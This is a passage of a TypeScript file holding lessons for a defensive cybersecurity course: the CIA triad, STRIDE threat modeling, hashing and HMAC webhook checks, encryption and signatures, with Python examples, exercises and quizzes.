import type { Lesson } from './types'

const md = (...lines: string[]) => lines.join('\n')
const NIST = 'https://csrc.nist.gov/glossary/term'
const OWASP_TM = 'https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html'

// Cybersecurity course: defensive security for software engineers. Ids and titles match plan.ts.
export const CYBER_LESSONS: Lesson[] = [
  {
    id: 'cyber-cia-threats',
    title: 'Security basics: CIA and threats',
    summary:
      'What security protects and how engineers think about it: the CIA triad, threats and vulnerabilities, risk as likelihood times impact, the attack surface, defense in depth and least privilege. The words every later lesson uses.',
    minutes: 45,
    videos: [
      { label: 'IBM Technology: What is the CIA Triad', url: 'https://www.youtube.com/watch?v=kPPFNrlN3zo' },
      { label: 'Professor Messer: The CIA Triad', url: 'https://www.youtube.com/watch?v=SBcDGb9l6yo' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## What security protects',
          'Security protects three things, the **CIA triad**. [[confidentiality|Confidentiality]]: only the right people can read the data. [[integrity|Integrity]]: nobody can change it without permission. [[availability|Availability]]: the service works when users need it.',
          '',
          'A bank app needs all three: strangers must not see your balance (C), nobody may change the amount you send (I), and you must be able to pay at the shop (A).',
        ),
      },
      {
        type: 'code',
        id: 'cia-incidents',
        caption: 'Every incident breaks at least one of the three. Name the letter first, and the fix becomes clearer.',
        code: `incidents = [
    ("A stolen laptop leaks customer emails", "C"),
    ("An attacker sets the price of a phone to 0", "I"),
    ("Fake traffic takes the shop offline for 3 hours", "A"),
]
for what, letter in incidents:
    print(letter, "-", what)
# C - A stolen laptop leaks customer emails
# I - An attacker sets the price of a phone to 0
# A - Fake traffic takes the shop offline for 3 hours`,
      },
      {
        type: 'text',
        md: md(
          '## Threats, vulnerabilities and risk',
          'A [[threat]] is something that can cause harm: a thief, a bot, an angry ex-employee. A [[vulnerability]] is a weakness the threat can use: a missing password check, an old library. [[risk|Risk]] is how bad it would be: **likelihood × impact**. You fix the biggest risks first, because you never have time to fix everything.',
        ),
      },
      {
        type: 'code',
        id: 'risk-scores',
        caption: 'Likelihood and impact from 1 (low) to 5 (high). The typo is the most likely problem, but it is not the biggest risk.',
        code: `risks = [
    ("SQL injection on the login form", 4, 5),
    ("Admin laptop lost on a train", 2, 4),
    ("Typo on the help page", 5, 1),
]
for name, likelihood, impact in sorted(risks, key=lambda r: r[1] * r[2], reverse=True):
    print(likelihood * impact, name)
# 20 SQL injection on the login form
# 8 Admin laptop lost on a train
# 5 Typo on the help page`,
      },
      {
        type: 'text',
        md: md(
          '## The attack surface',
          'The [[attack surface]] is every place where an attacker can send something into your system: forms, API endpoints, file uploads, admin pages, open ports, the libraries you install. Every new endpoint is a new door. Turning off an old API that nobody uses makes the system safer without writing any security code.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Defense in depth and least privilege',
          '[[defense in depth|Defense in depth]] means several layers, so one mistake is not the end: a firewall, then a login, then a permission check, then encrypted data. [[least privilege|Least privilege]] means each user and each service gets only the access its job needs. A reporting service that can only **read** the database cannot delete it, even if an attacker takes it over.',
        ),
      },
      {
        type: 'code',
        id: 'least-privilege',
        caption: 'Deny by default: a role that is not in the table gets nothing.',
        code: `PERMISSIONS = {
    "viewer": {"read"},
    "editor": {"read", "write"},
    "admin": {"read", "write", "delete"},
}

def can(role, action):
    return action in PERMISSIONS.get(role, set())

print(can("editor", "write"))    # True
print(can("editor", "delete"))   # False
print(can("intern", "read"))     # False`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: 'In **C and C++** a program can read or write past the end of an array, and attackers use that to take over the program. Chromium reports that about **70%** of its serious security bugs are memory safety problems. **Python, Java, Go and JavaScript** check array bounds for you, and **Rust** checks memory use when it compiles, so this whole group of bugs mostly disappears. The other bugs in this course (injection, missing permission checks, leaked secrets) happen in every language.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How do you think about security for a new feature?” Name what you protect (C, I or A), who might attack and how (threats), where they can get in (attack surface), then the layers you add (defense in depth) and the least access each part needs (least privilege). Fix the highest **likelihood × impact** first.',
      },
      {
        type: 'exercise',
        id: 'top-risks',
        title: 'The risks to fix first',
        prompt: '`risks` is a list of `(name, likelihood, impact)`. Return the **names** of the risks whose score `likelihood * impact` is at least `threshold`, highest score first. When two scores are equal, keep the order of the list.',
        starter: `def top_risks(risks, threshold):
    # your code here
    pass`,
        tests: `R = [("typo", 5, 1), ("sql injection", 4, 5), ("lost laptop", 2, 4), ("weak admin password", 4, 4)]
assert top_risks(R, 8) == ["sql injection", "weak admin password", "lost laptop"]
assert top_risks(R, 20) == ["sql injection"]
assert top_risks(R, 25) == []
assert top_risks([("a", 2, 3), ("b", 3, 2)], 6) == ["a", "b"]`,
        hint: 'Keep the risks with a score of at least `threshold`, then use `sorted(..., key=..., reverse=True)`. Python’s sort is stable, so equal scores keep their order.',
        solution: `def top_risks(risks, threshold):
    kept = [r for r in risks if r[1] * r[2] >= threshold]
    kept = sorted(kept, key=lambda r: r[1] * r[2], reverse=True)
    return [name for name, likelihood, impact in kept]`,
      },
      {
        type: 'exercise',
        id: 'open-doors',
        title: 'Find the open doors',
        prompt: 'Each endpoint is a dict with `path`, `public` (reachable from the internet) and `auth` (needs a login). Return the paths that are **public and need no login**, sorted. These are the first places to review.',
        starter: `def open_doors(endpoints):
    # your code here
    pass`,
        tests: `E = [
    {"path": "/login", "public": True, "auth": False},
    {"path": "/admin/users", "public": True, "auth": False},
    {"path": "/orders", "public": True, "auth": True},
    {"path": "/internal/metrics", "public": False, "auth": False},
]
assert open_doors(E) == ["/admin/users", "/login"]
assert open_doors([]) == []
assert open_doors([{"path": "/a", "public": False, "auth": False}]) == []`,
        hint: 'Keep `e["path"]` when `e["public"]` is true and `e["auth"]` is false, then sort.',
        solution: `def open_doors(endpoints):
    return sorted(e["path"] for e in endpoints if e["public"] and not e["auth"])`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'A shop is offline for an hour, but no data was read or changed. Which part of the CIA triad was hit?', answer: 'Availability: users could not use the service when they needed it.' },
          { question: 'Why does a reporting service get read-only access to the database?', answer: 'Least privilege: if an attacker takes over the service, they can read but not change or delete the data.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST glossary: Confidentiality', url: `${NIST}/confidentiality` },
      { label: 'NIST glossary: Risk', url: `${NIST}/risk` },
      { label: 'OWASP: Attack Surface Analysis Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Attack_Surface_Analysis_Cheat_Sheet.html' },
      { label: 'Chromium: Memory safety', url: 'https://www.chromium.org/Home/chromium-security/memory-safety/' },
    ],
  },
  {
    id: 'cyber-threat-modeling',
    title: 'Threat modeling with STRIDE',
    summary:
      'Find security problems while the design is still on the whiteboard: the four questions of threat modeling, a data flow diagram with trust boundaries, the six STRIDE threats, ranking them and choosing a response for each.',
    minutes: 50,
    videos: [
      { label: 'Netsec Explained: STRIDE threat modeling for beginners', url: 'https://www.youtube.com/watch?v=rEnJYNkUde0' },
      { label: 'Adam Shostack: The world’s shortest threat modeling course', url: 'https://www.youtube.com/watch?v=2pvprvsr1lo' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Four questions',
          'A [[threat model]] answers four questions: **What are we working on? What can go wrong? What are we going to do about it? Did we do a good enough job?** You ask them while the feature is still a design, because moving a box on a whiteboard is much cheaper than fixing code in production.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Draw the system',
          'Start with a [[data flow diagram]]: the people and outside systems, your processes (servers, workers), your data stores and the arrows between them. Then draw the [[trust boundary|trust boundaries]]: lines where data moves from a less trusted place to a more trusted one, like from the internet into your API. Most attacks cross one, so every crossing needs checks.',
        ),
      },
      {
        type: 'diagram',
        caption: 'A photo upload feature. The two boxes are trust zones; every arrow that leaves one crosses a trust boundary.',
        mermaid: `flowchart TD
  subgraph internet["Internet"]
    U["User's browser"]
  end
  subgraph company["Company network"]
    A["API server"] --> D[("Database")]
    A --> S[("Photo storage")]
    W["Resize worker"] --> S
  end
  U -- "upload photo, session cookie" --> A
  A -- "job: resize photo 42" --> W`,
      },
      {
        type: 'text',
        md: md(
          '## STRIDE: six things that go wrong',
          '[[stride|STRIDE]] is a checklist for “what can go wrong?”. Each letter breaks one security property:',
          '',
          '| Threat | Breaks | Example |',
          '|---|---|---|',
          '| **S**poofing | Authentication | Someone logs in with a stolen session cookie |',
          '| **T**ampering | Integrity | A user changes `price=100` to `price=1` in a request |',
          '| **R**epudiation | Non-repudiation | A user says “I never deleted that”, and there is no log |',
          '| **I**nformation disclosure | Confidentiality | An error page shows the database password |',
          '| **D**enial of service | Availability | A bot sends 10,000 huge uploads a minute |',
          '| **E**levation of privilege | Authorization | A normal user opens `/admin` and it works |',
        ),
      },
      {
        type: 'code',
        id: 'stride-table',
        caption: 'Walk every element and every arrow of the diagram through all six letters.',
        code: `STRIDE = {
    "S": "Authentication",
    "T": "Integrity",
    "R": "Non-repudiation",
    "I": "Confidentiality",
    "D": "Availability",
    "E": "Authorization",
}
for letter in "STRIDE":
    print(f"Upload arrow, {letter}: what breaks {STRIDE[letter]}?")
# Upload arrow, S: what breaks Authentication?
# Upload arrow, T: what breaks Integrity?
# Upload arrow, R: what breaks Non-repudiation?
# Upload arrow, I: what breaks Confidentiality?
# Upload arrow, D: what breaks Availability?
# Upload arrow, E: what breaks Authorization?`,
      },
      {
        type: 'text',
        md: md(
          '## From threats to fixes',
          'Rank the threats by **likelihood × impact**, then give each one a response. **Mitigate**: add a control that makes it less likely (a size limit on uploads). **Eliminate**: remove the feature that causes it. **Transfer**: give the risk to someone else, like a payment provider. **Accept**: write down why you live with it. Every response that needs work becomes a ticket.',
        ),
      },
      {
        type: 'code',
        id: 'threat-list',
        caption: 'A threat list for the upload feature, biggest risk first.',
        code: `threats = [
    ("D", "Huge files fill the disk", 4, 4, "mitigate: 5 MB limit"),
    ("E", "User edits photo 42 of another user", 3, 4, "mitigate: owner check"),
    ("I", "Photo metadata shows home GPS location", 3, 3, "mitigate: strip EXIF"),
    ("R", "User denies uploading an image", 2, 2, "accept: keep upload log"),
]
for letter, what, likelihood, impact, response in sorted(threats, key=lambda t: t[2] * t[3], reverse=True):
    print(likelihood * impact, letter, what, "->", response)
# 16 D Huge files fill the disk -> mitigate: 5 MB limit
# 12 E User edits photo 42 of another user -> mitigate: owner check
# 9 I Photo metadata shows home GPS location -> mitigate: strip EXIF
# 4 R User denies uploading an image -> accept: keep upload log`,
      },
      {
        type: 'callout',
        tone: 'warning',
        md: 'A threat model is not a document you write once. When the design changes (a new endpoint, a new data store, a new partner), the diagram changes, and so do the threats. Keep it next to the code and update it in the same pull request.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Threat model this feature.” Draw the data flow diagram first and mark the trust boundaries out loud. Then go through STRIDE on each boundary crossing, rank by likelihood × impact, and give a response for the top three. Interviewers care more about this order than about finding every threat.',
      },
      {
        type: 'exercise',
        id: 'boundary-crossings',
        title: 'Arrows that cross a boundary',
        prompt: '`zones` maps each element to its trust zone, and `flows` is a list of `(source, target)` arrows. Return the arrows whose two ends are in **different zones**, in the order of `flows`. These are the arrows to check first.',
        starter: `def boundary_crossings(flows, zones):
    # your code here
    pass`,
        tests: `Z = {"browser": "internet", "api": "company", "db": "company", "worker": "company", "partner": "partner"}
F = [("browser", "api"), ("api", "db"), ("api", "worker"), ("api", "partner"), ("partner", "api")]
assert boundary_crossings(F, Z) == [("browser", "api"), ("api", "partner"), ("partner", "api")]
assert boundary_crossings([("api", "db")], Z) == []
assert boundary_crossings([], Z) == []`,
        hint: 'Keep `(a, b)` when `zones[a] != zones[b]`.',
        solution: `def boundary_crossings(flows, zones):
    return [(a, b) for a, b in flows if zones[a] != zones[b]]`,
      },
      {
        type: 'exercise',
        id: 'stride-count',
        title: 'Which letters are missing?',
        prompt: 'Each threat in `threats` is a `(letter, description)` pair, where the letter is one of `S`, `T`, `R`, `I`, `D`, `E`. Return the STRIDE letters that have **no** threat yet, in the order `"STRIDE"`, as one string. A missing letter is a question nobody asked.',
        starter: `def missing_letters(threats):
    # your code here
    pass`,
        tests: `assert missing_letters([("S", "stolen cookie"), ("D", "huge uploads"), ("S", "guessed password")]) == "TRIE"
assert missing_letters([(c, "x") for c in "STRIDE"]) == ""
assert missing_letters([]) == "STRIDE"`,
        hint: 'Put the letters you have in a set, then keep each letter of `"STRIDE"` that is not in it.',
        solution: `def missing_letters(threats):
    seen = {letter for letter, _ in threats}
    return "".join(c for c in "STRIDE" if c not in seen)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Where in a data flow diagram do you look for threats first?', answer: 'At the trust boundaries: the arrows where data moves from a less trusted zone, like the internet, into a more trusted one.' },
          { question: 'A normal user changes the URL to /admin and the admin page opens. Which STRIDE letter is it?', answer: 'E, elevation of privilege: the user got rights they should not have, so authorization is broken.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Threat Modeling Cheat Sheet', url: OWASP_TM },
      { label: 'Threat Modeling Manifesto', url: 'https://www.threatmodelingmanifesto.org/' },
      { label: 'Microsoft: STRIDE threat categories', url: 'https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool-threats' },
      { label: 'OWASP: Threat Modeling Process', url: 'https://owasp.org/www-community/Threat_Modeling_Process' },
    ],
  },
  {
    id: 'cyber-hashing',
    title: 'Hashing and integrity',
    summary:
      'A cryptographic hash is a short fingerprint of any data. Learn how it proves that a file was not changed, which hashes are broken, and why you need a secret key (HMAC) to prove who sent a message, like a webhook from GitHub or Stripe.',
    minutes: 45,
    videos: [{ label: 'Computerphile: Hashing Algorithms and Security', url: 'https://www.youtube.com/watch?v=b4b8ktEV4Bg' }],
    blocks: [
      {
        type: 'text',
        md: md(
          '## A hash is a fingerprint',
          'A [[cryptographic hash]] like SHA-256 turns any data into a short fingerprint of fixed length. The same input always gives the same fingerprint, a tiny change gives a completely different one, and you cannot go back from the fingerprint to the data.',
        ),
      },
      {
        type: 'code',
        id: 'sha256-fingerprint',
        caption: 'One digit changed, and the whole fingerprint changed. A SHA-256 hex digest is always 64 characters.',
        code: `import hashlib

for text in ["Pay An 100 USD", "Pay An 900 USD"]:
    digest = hashlib.sha256(text.encode()).hexdigest()
    print(digest[:16], len(digest))
# aa1197d2e2556286 64
# 5a3d9c6a1ce015a7 64`,
      },
      {
        type: 'text',
        md: md(
          '## Checking that nothing changed',
          'Hashes protect [[integrity]]. A download page publishes the SHA-256 of the file; after downloading, you hash your copy and compare. If even one byte was changed on the way, by a broken mirror or by an attacker, the fingerprints do not match.',
        ),
      },
      {
        type: 'code',
        id: 'check-download',
        caption: 'Hash the copy you got and compare it with the published fingerprint.',
        code: `import hashlib

published = hashlib.sha256(b"installer v2.1").hexdigest()
for name, data in [("mirror A", b"installer v2.1"), ("mirror B", b"installer v2.1 + malware")]:
    ok = hashlib.sha256(data).hexdigest() == published
    print(name, "OK" if ok else "CHANGED")
# mirror A OK
# mirror B CHANGED`,
      },
      {
        type: 'text',
        md: md(
          '## Not every hash is for security',
          'Python’s built-in `hash()` and checksums like CRC32 are for speed, not for attackers. MD5 and SHA-1 are **broken**: in 2017 researchers made two different PDF files with the same SHA-1, a **collision**. For security, use **SHA-256** or SHA-3. Passwords need a special slow hash; that comes in Module 3.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## A hash alone does not prove who sent it',
          'If an attacker can change the message, they can also compute a new hash for it. To prove the sender, mix in a secret key that only the two sides know: that is an [[hmac|HMAC]]. GitHub and Stripe sign every webhook this way: they send `HMAC-SHA256(secret, body)` in a header, and your server computes it again and compares.',
        ),
      },
      {
        type: 'code',
        id: 'webhook-hmac',
        caption: 'The secret and body are GitHub’s own test values from its webhook docs, so the signature must match theirs.',
        code: `import hashlib
import hmac

secret = b"It's a Secret to Everybody"
body = b"Hello, World!"
received = "sha256=757107ea0eb2509fc211221cce984b8a37570b6d7586c22c46f4379c8b043e17"

expected = "sha256=" + hmac.new(secret, body, hashlib.sha256).hexdigest()
print(hmac.compare_digest(expected, received))   # True

forged = "sha256=" + hmac.new(b"a guess", body, hashlib.sha256).hexdigest()
print(hmac.compare_digest(forged, received))     # False`,
      },
      {
        type: 'callout',
        tone: 'warning',
        md: 'Compare signatures with `hmac.compare_digest`, never with `==`. A plain `==` stops at the first different character, so an attacker who measures response times can guess a signature one character at a time. `compare_digest` always takes the same time.',
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Java**: `MessageDigest.getInstance("SHA-256")` and `Mac.getInstance("HmacSHA256")`, compare with `MessageDigest.isEqual`. **Node.js**: `crypto.createHash` / `crypto.createHmac`, compare with `crypto.timingSafeEqual`. **Go**: `crypto/sha256`, `crypto/hmac` and `hmac.Equal`. Same ideas everywhere; Python ships all of it in the standard library.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How do you check that a webhook really came from the payment provider?” Share a secret with the provider. For each request, compute HMAC-SHA256 of the **raw body** with that secret, compare it with the signature header in constant time, and reject old timestamps so a recorded request cannot be sent again.',
      },
      {
        type: 'exercise',
        id: 'verify-webhook',
        title: 'Verify a webhook',
        prompt: 'Return `True` when `signature` equals `"sha256="` followed by the hex HMAC-SHA256 of `body` with `secret` (both are bytes). Compare with `hmac.compare_digest`.',
        starter: `import hashlib
import hmac

def verify_webhook(secret, body, signature):
    # your code here
    pass`,
        tests: `GOOD = "sha256=757107ea0eb2509fc211221cce984b8a37570b6d7586c22c46f4379c8b043e17"
assert verify_webhook(b"It's a Secret to Everybody", b"Hello, World!", GOOD) is True
assert verify_webhook(b"It's a Secret to Everybody", b"Hello, World?", GOOD) is False
assert verify_webhook(b"other secret", b"Hello, World!", GOOD) is False
assert verify_webhook(b"It's a Secret to Everybody", b"Hello, World!", GOOD[7:]) is False`,
        hint: 'Build `"sha256=" + hmac.new(secret, body, hashlib.sha256).hexdigest()` and pass it with `signature` to `hmac.compare_digest`.',
        solution: `import hashlib
import hmac

def verify_webhook(secret, body, signature):
    expected = "sha256=" + hmac.new(secret, body, hashlib.sha256).hexdigest()
    return hmac.compare_digest(expected, signature)`,
      },
      {
        type: 'exercise',
        id: 'changed-files',
        title: 'Which files changed?',
        prompt: '`known` maps a file name to the SHA-256 hex digest saved last week. `files` maps a file name to its bytes today. Return the sorted names that are **new** or whose content **changed**.',
        starter: `import hashlib

def changed_files(known, files):
    # your code here
    pass`,
        tests: `import hashlib
h = lambda b: hashlib.sha256(b).hexdigest()
KNOWN = {"app.py": h(b"print(1)"), "config.ini": h(b"debug=false")}
assert changed_files(KNOWN, {"app.py": b"print(1)", "config.ini": b"debug=false"}) == []
assert changed_files(KNOWN, {"app.py": b"print(1)", "config.ini": b"debug=true"}) == ["config.ini"]
assert changed_files(KNOWN, {"app.py": b"print(2)", "backdoor.py": b"x"}) == ["app.py", "backdoor.py"]`,
        hint: 'For each name, compare `known.get(name)` with `hashlib.sha256(data).hexdigest()`; a missing name gives `None`, which never matches.',
        solution: `import hashlib

def changed_files(known, files):
    return sorted(name for name, data in files.items() if known.get(name) != hashlib.sha256(data).hexdigest())`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why is a plain SHA-256 of a webhook body not enough to prove it came from Stripe?', answer: 'Anyone who changes the body can compute a new SHA-256. An HMAC needs the shared secret, which the attacker does not have.' },
          { question: 'Which hash would you use to check a download today: MD5, SHA-1 or SHA-256?', answer: 'SHA-256. MD5 and SHA-1 have known collisions, so an attacker can make two files with the same fingerprint.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'Python docs: hashlib', url: 'https://docs.python.org/3/library/hashlib.html' },
      { label: 'Python docs: hmac.compare_digest', url: 'https://docs.python.org/3/library/hmac.html#hmac.compare_digest' },
      { label: 'GitHub docs: Validating webhook deliveries', url: 'https://docs.github.com/en/webhooks/using-webhooks/validating-webhook-deliveries' },
      { label: 'SHAttered: the first SHA-1 collision', url: 'https://shattered.io/' },
    ],
  },
  {
    id: 'cyber-encryption',
    title: 'Symmetric and asymmetric encryption',
    summary:
      'Encryption keeps data secret. Learn the two kinds and why real systems use both, why encryption must also detect tampering (authenticated encryption), why a nonce must never repeat, and why you use a well-known library instead of writing your own.',
    minutes: 50,
    videos: [
      { label: 'Computerphile: Public Key Cryptography', url: 'https://www.youtube.com/watch?v=GSIDS_lvRv4' },
      { label: 'Simply Explained: Asymmetric encryption', url: 'https://www.youtube.com/watch?v=AQDCe585Lnc' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Two kinds of encryption',
          'In [[symmetric encryption]] one secret key locks and unlocks the data; it is very fast (AES). In [[asymmetric encryption]] each side has a key pair: anyone can lock with the [[public key]], only the [[private key]] unlocks; it is slow (RSA, elliptic curves). Real systems like TLS use both: asymmetric to agree on a key, then symmetric for the data.',
        ),
      },
      {
        type: 'code',
        id: 'xor-symmetric',
        caption: 'A toy symmetric cipher: XOR with a random key of the same length. The same key encrypts and decrypts.',
        code: `import secrets

message = b"PAY 100 USD"
key = secrets.token_bytes(len(message))

ciphertext = bytes(m ^ k for m, k in zip(message, key))
print(ciphertext == message)                                  # False
print(bytes(c ^ k for c, k in zip(ciphertext, key)))          # b'PAY 100 USD'`,
      },
      {
        type: 'code',
        id: 'toy-rsa',
        caption: 'Toy RSA with tiny primes, only to see the idea. Real keys are 2048 bits or more, and you never write this yourself.',
        code: `p, q = 61, 53
n = p * q                          # part of the public key
phi = (p - 1) * (q - 1)
e = 17                             # public exponent
d = pow(e, -1, phi)                # private exponent: needs p and q
print(n, d)                        # 3233 2753

message = 65
locked = pow(message, e, n)        # anyone can do this with (e, n)
print(locked)                      # 2790
print(pow(locked, d, n))           # 65: only the owner of d can do this`,
      },
      {
        type: 'text',
        md: md(
          '## Secret is not enough: detect tampering',
          'Encryption hides the data, but it does not always stop changes. With many ciphers an attacker who guesses the message can flip bits in the ciphertext and change the meaning without the key. That is why you use [[authenticated encryption]] like **AES-GCM** or **ChaCha20-Poly1305**: decryption fails if a single byte was changed.',
        ),
      },
      {
        type: 'code',
        id: 'bit-flip',
        caption: 'The attacker never sees the key, but knows the message format. With the toy cipher, they turn 100 into 900.',
        code: `import secrets

message = b"PAY 100 USD"
key = secrets.token_bytes(len(message))
ciphertext = bytes(m ^ k for m, k in zip(message, key))

change = bytes(a ^ b for a, b in zip(b"PAY 100 USD", b"PAY 900 USD"))
forged = bytes(c ^ x for c, x in zip(ciphertext, change))      # no key needed
print(bytes(f ^ k for f, k in zip(forged, key)))              # b'PAY 900 USD'`,
      },
      {
        type: 'text',
        md: md(
          '## Use a library, and never reuse a nonce',
          'Do not invent or write your own cipher: use a well-known library. In Python that is the `cryptography` package. AES-GCM needs a [[nonce]], a number used once: a new random 12-byte value for **every** message with the same key. Reusing one can reveal the messages.',
          '',
          '```python',
          'import os',
          'from cryptography.hazmat.primitives.ciphers.aead import AESGCM',
          '',
          'key = AESGCM.generate_key(bit_length=256)   # keep it in a key manager, not in code',
          'nonce = os.urandom(12)                      # new for every message',
          'box = AESGCM(key).encrypt(nonce, b"ID card 0123", None)',
          'print(AESGCM(key).decrypt(nonce, box, None))   # b\'ID card 0123\'',
          '```',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Where data is encrypted',
          '**In transit**: TLS between the browser and your server, and between your own services. **At rest**: on the disk, in the database or in backups, so a stolen disk shows only noise. **End to end**: only the two users hold the keys, like Signal or WhatsApp, so not even the company can read the messages. In every case, the real secret is the key.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Java**: `Cipher.getInstance("AES/GCM/NoPadding")`. **Node.js**: `crypto.createCipheriv("aes-256-gcm", key, iv)`. **Go**: `cipher.NewGCM` in the standard library. Python’s standard library has hashes and HMAC but **no AES**, so Python projects add the `cryptography` package. Old modes like AES-ECB and AES-CBC without a MAC are traps in every language.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How would you store customers’ ID card numbers?” Store only what you need. Encrypt the field with AES-GCM through a well-known library, a new nonce per value, the key in a key manager (not in the code or the database), access to the key for the one service that needs it, and every decryption logged.',
      },
      {
        type: 'exercise',
        id: 'xor-cipher',
        title: 'One function locks and unlocks',
        prompt: 'Write `xor_cipher(data, key)` for bytes: XOR each byte of `data` with the key byte at the same position, repeating the key when it is shorter. Calling it twice with the same key must give back the original.',
        starter: `def xor_cipher(data, key):
    # your code here
    pass`,
        tests: `assert xor_cipher(b"AB", b"\\x01\\x02") == b"@@"
assert xor_cipher(xor_cipher(b"PAY 100 USD", b"k3y"), b"k3y") == b"PAY 100 USD"
assert xor_cipher(b"", b"key") == b""
assert xor_cipher(b"aaaa", b"\\x01") == b"\`\`\`\`"`,
        hint: 'Use `key[i % len(key)]` for the byte at position `i`, and build the result with `bytes(...)`.',
        solution: `def xor_cipher(data, key):
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))`,
      },
      {
        type: 'exercise',
        id: 'forge-ciphertext',
        title: 'Change the amount without the key',
        prompt: 'The attacker has `ciphertext` (a toy XOR cipher), knows the original message `known` and wants it to decrypt to `wanted` (same length). Return the forged ciphertext. You do not get the key.',
        starter: `def forge(ciphertext, known, wanted):
    # your code here
    pass`,
        tests: `import secrets
msg = b"PAY 100 USD"
key = secrets.token_bytes(len(msg))
ct = bytes(m ^ k for m, k in zip(msg, key))
forged = forge(ct, msg, b"PAY 900 USD")
assert bytes(f ^ k for f, k in zip(forged, key)) == b"PAY 900 USD"
assert forge(ct, msg, msg) == ct`,
        hint: 'XOR each ciphertext byte with `known_byte ^ wanted_byte`. The key cancels out.',
        solution: `def forge(ciphertext, known, wanted):
    return bytes(c ^ k ^ w for c, k, w in zip(ciphertext, known, wanted))`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'TLS uses asymmetric keys at the start of a connection and symmetric keys after. Why both?', answer: 'Asymmetric keys let two strangers agree on a secret safely; symmetric encryption is much faster for all the data that follows.' },
          { question: 'Why AES-GCM and not plain encryption without a MAC?', answer: 'AES-GCM also detects changes: decryption fails if the ciphertext was modified, so bit-flipping attacks do not work.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Cryptographic Storage Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html' },
      { label: 'cryptography docs: Authenticated encryption (AES-GCM)', url: 'https://cryptography.io/en/latest/hazmat/primitives/aead/' },
      { label: 'cryptography docs: Fernet, the simple option', url: 'https://cryptography.io/en/latest/fernet/' },
      { label: 'Wikipedia: Authenticated encryption', url: 'https://en.wikipedia.org/wiki/Authenticated_encryption' },
    ],
  },
  {
    id: 'cyber-signatures',
    title: 'Signatures and certificates',
    summary:
      'A digital signature proves who wrote a message and that nobody changed it. Learn how signing and checking work, how they differ from an HMAC, how certificates use signatures to vouch for a website, and why expired certificates take sites down.',
    minutes: 45,
    videos: [{ label: 'Computerphile: What are Digital Signatures?', url: 'https://www.youtube.com/watch?v=s22eJ1eVLTU' }],
    blocks: [
      {
        type: 'text',
        md: md(
          '## A signature proves who and what',
          'A [[digital signature]] is made with a **private key** over the hash of a message. Anyone with the matching **public key** can check it. If the check passes, the message was not changed (integrity) and it came from the owner of the private key (authenticity). The owner cannot later deny it, which fixes the R of STRIDE.',
        ),
      },
      {
        type: 'code',
        id: 'toy-signature',
        caption: 'The toy RSA key from the last lesson (n = 3233). Sign with d, check with e: the changed message fails.',
        code: `import hashlib

n, e, d = 3233, 17, 2753              # public (n, e), private d

def fingerprint(message):
    return int(hashlib.sha256(message).hexdigest(), 16) % n

release = b"Release v2.1 is safe"
signature = pow(fingerprint(release), d, n)       # only the owner of d
print(signature)                                  # 53

print(pow(signature, e, n) == fingerprint(release))                         # True
print(pow(signature, e, n) == fingerprint(b"Release v2.1 is safe + malware"))  # False`,
      },
      {
        type: 'text',
        md: md(
          '## Signature or HMAC?',
          'An [[hmac|HMAC]] uses one shared secret, so both sides can create it: good between your server and one partner. A signature uses a key pair, so only the owner can create it and **everyone** can check it: good for software updates, app stores, package registries and tokens checked by many services.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Certificates are signed public keys',
          'A [[certificate]] says “this public key belongs to shop.example”, signed by a [[certificate authority]]. Your browser trusts a short list of root CAs and follows the chain of signatures from the site to one of them (you saw this in the TLS lesson). It also checks the name and the dates: a certificate is valid only between `not_before` and `not_after`.',
        ),
      },
      {
        type: 'code',
        id: 'cert-dates',
        caption: 'An expired certificate makes browsers block the site. Let’s Encrypt certificates last 90 days, so renewal must be automatic.',
        code: `from datetime import date

certs = [
    ("shop.example", date(2027, 11, 1), date(2028, 1, 30)),
    ("api.shop.example", date(2027, 9, 1), date(2027, 11, 30)),
]
today = date(2027, 12, 1)
for name, not_before, not_after in certs:
    if not_before <= today <= not_after:
        print(name, "valid,", (not_after - today).days, "days left")
    else:
        print(name, "EXPIRED: browsers will block it")
# shop.example valid, 60 days left
# api.shop.example EXPIRED: browsers will block it`,
      },
      {
        type: 'text',
        md: md(
          '## Signatures you use every day',
          'Phones only install apps signed by the developer. Operating systems check the signature of every update before installing it. Package registries and container images can be signed, so you know the code came from its author. Tokens like JWT are signed, so any service can check them without calling the login server; that comes in Module 3.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Java**: `Signature.getInstance("SHA256withECDSA")`. **Node.js**: `crypto.sign` / `crypto.verify`. **Go**: `crypto/ed25519` in the standard library. **Python**: the `cryptography` package (`Ed25519PrivateKey`). Modern choices are Ed25519 and ECDSA; RSA keys must be 2048 bits or more.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How do you make sure users install only your real app update?” Sign each release with a private key that lives in a protected signing service, ship the public key inside the app, and make the app refuse any update whose signature does not check. An HMAC would not work: every copy of the app would hold the secret.',
      },
      {
        type: 'exercise',
        id: 'expiring-soon',
        title: 'Certificates to renew',
